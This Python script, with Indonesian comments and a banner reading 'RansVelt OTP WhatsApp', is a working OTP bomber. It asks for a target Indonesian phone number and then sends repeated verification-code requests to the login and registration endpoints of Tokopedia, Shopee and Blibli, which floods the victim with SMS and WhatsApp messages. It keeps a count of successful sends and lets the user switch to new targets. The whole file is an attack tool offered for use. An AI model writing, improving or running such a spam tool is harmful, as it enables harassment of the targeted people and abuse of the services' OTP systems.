#!/usr/bin/env python3
# ╔══════════════════════════════════════╗
# ║      RANSVELT OTP WHATSAPP v1.1      ║
# ║       Powered by Nethraven AI        ║
# ╚══════════════════════════════════════╝

import requests
import json
import os
import time
import random
import sys
from colorama import Fore, Style, init

init(autoreset=True)

# ================== LOAD CONFIG (opsional) ==================
DEFAULT_JUMLAH = 10
DEFAULT_DELAY  = 3

if os.path.exists("config.json"):
    with open("config.json") as f:
        config = json.load(f)
    DEFAULT_JUMLAH = int(config.get("jumlah_spam", 10))
    DEFAULT_DELAY  = int(config.get("delay", 3))

HEADERS = {
    "User-Agent": "Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 "
                  "(KHTML, like Gecko) Chrome/120.0 Mobile Safari/537.36",
    "Content-Type": "application/json"
}

# ================== DAFTAR API OTP ==================
def api_tokopedia(no):
    url = "https://www.tokopedia.com/handset/api/v2/otp/request"
    payload = {"phone": no, "channel": "sms"}
    return requests.post(url, json=payload, headers=HEADERS, timeout=10).status_code == 200

def api_shopee(no):
    url = "https://shopee.co.id/api/v4/account/login_by_phone_or_email/send_otp"
    payload = {"phone": no, "type": "whatsapp", "scenario": "login_by_whatsapp"}
    return requests.post(url, json=payload, headers=HEADERS, timeout=10).status_code == 200

def api_blibli(no):
    url = "https://www.blibli.com/backend/_generate-login-otp"
    payload = {"msisdn": no, "reqType": "REGISTRATION"}
    return requests.post(url, data=payload, headers=HEADERS, timeout=10).status_code == 200

API_LIST = {
    "tokopedia": api_tokopedia,
    "shopee":    api_shopee,
    "blibli":    api_blibli
}

# ================== BANNER ==================
def banner():
    print(Fore.CYAN + Style.BRIGHT + """
╔═══════════════════════════════════════╗
║   ⚡ RANSVELT OTP WHATSAPP ⚡ v1.1     ║
║        Powered by Nethraven AI        ║
╚═══════════════════════════════════════╝
""")

# ================== INPUT TARGET ==================
def input_target():
    while True:
        no = input(Fore.YELLOW + "[?] Masukkan nomor target (62xxx): ").strip()

        if not no.isdigit():
            print(Fore.RED + "[!] Nomor harus angka semua!\n")
            continue
        if not no.startswith("62"):
            print(Fore.RED + "[!] Awali dengan 62 (contoh: 628123456789)\n")
            continue
        return no

def input_jumlah():
    try:
        val = input(Fore.YELLOW + f"[?] Jumlah kirim (default {DEFAULT_JUMLAH}): ").strip()
        return int(val) if val else DEFAULT_JUMLAH
    except ValueError:
        return DEFAULT_JUMLAH

def input_delay():
    try:
        val = input(Fore.YELLOW + f"[?] Delay/detik (default {DEFAULT_DELAY}): ").strip()
        return int(val) if val else DEFAULT_DELAY
    except ValueError:
        return DEFAULT_DELAY

# ================== PROSES ==================
def kirim_otp(target, jumlah, delay):
    mode = input(Fore.YELLOW + "[?] Mode [1=random / 2=all]: ").strip()
    mode = "all" if mode == "2" else "random"

    print(Fore.CYAN + "\n[*] Target : " + target)
    print("[*] Mode   : " + mode.upper())
    print(f"[*] Jumlah : {jumlah}x")
    print(f"[*] Delay  : {delay}s")
    print("-" * 45 + "\n")

    sukses, gagal = 0, 0
    for i in range(1, jumlah + 1):
        apis = list(API_LIST.values()) if mode == "all" else [random.choice(list(API_LIST.values()))]

        for api in apis:
            try:
                if api(target):
                    sukses += 1
                    print(Fore.GREEN + f"[{i}/{jumlah}] ✅ Terkirim via {api.__name__}")
                else:
                    gagal += 1
                    print(Fore.RED + f"[{i}/{jumlah}] ❌ Gagal ({api.__name__})")
            except Exception as e:
                gagal += 1
                print(Fore.RED + f"[{i}/{jumlah}] ❌ Error ({api.__name__})")

        time.sleep(delay)

    print("\n" + "-" * 45)
    print(Fore.GREEN + Style.BRIGHT + f"[✓] SELESAI → Sukses: {sukses} | Gagal: {gagal}\n")

# ================== MAIN ==================
def main():
    banner()

    # Loop utama biar bisa ganti target tanpa restart
    while True:
        target = input_target()
        jumlah = input_jumlah()
        delay  = input_delay()
        kirim_otp(target, jumlah, delay)

        ulang = input(Fore.CYAN + "[?] Ulangi dengan target lain? [y/n]: ").strip().lower()
        if ulang != "y":
            print(Fore.CYAN + "\n[•] Makasih udah pakai RansVelt OTP WhatsApp! 👋\n")
            break
        print("\n")

if __name__ == "__main__":
    main()
